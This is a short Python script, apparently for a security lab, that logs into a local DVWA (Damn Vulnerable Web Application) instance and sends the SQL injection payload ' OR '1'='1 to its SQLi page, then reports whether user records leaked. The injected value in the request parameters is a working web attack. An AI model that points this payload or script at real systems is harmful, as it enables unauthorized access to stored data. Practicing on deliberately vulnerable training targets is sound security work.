"""Confirm an authenticated session can reach and trigger DVWA SQLi."""

from dvwa_login import get_session

BASE = "http://localhost:8080"

# Reuse the live authenticated session object directly.
session = get_session()

resp = session.get(
    f"{BASE}/vulnerabilities/sqli/",
    params={"id": "1' OR '1'='1", "Submit": "Submit"},
)

if "First name" in resp.text or "Surname" in resp.text:
    print("\nSQLi CONFIRMED: injection returned user data.")
else:
    print("\nSQLi not triggered.")
    print("Response snippet:", resp.text[:300])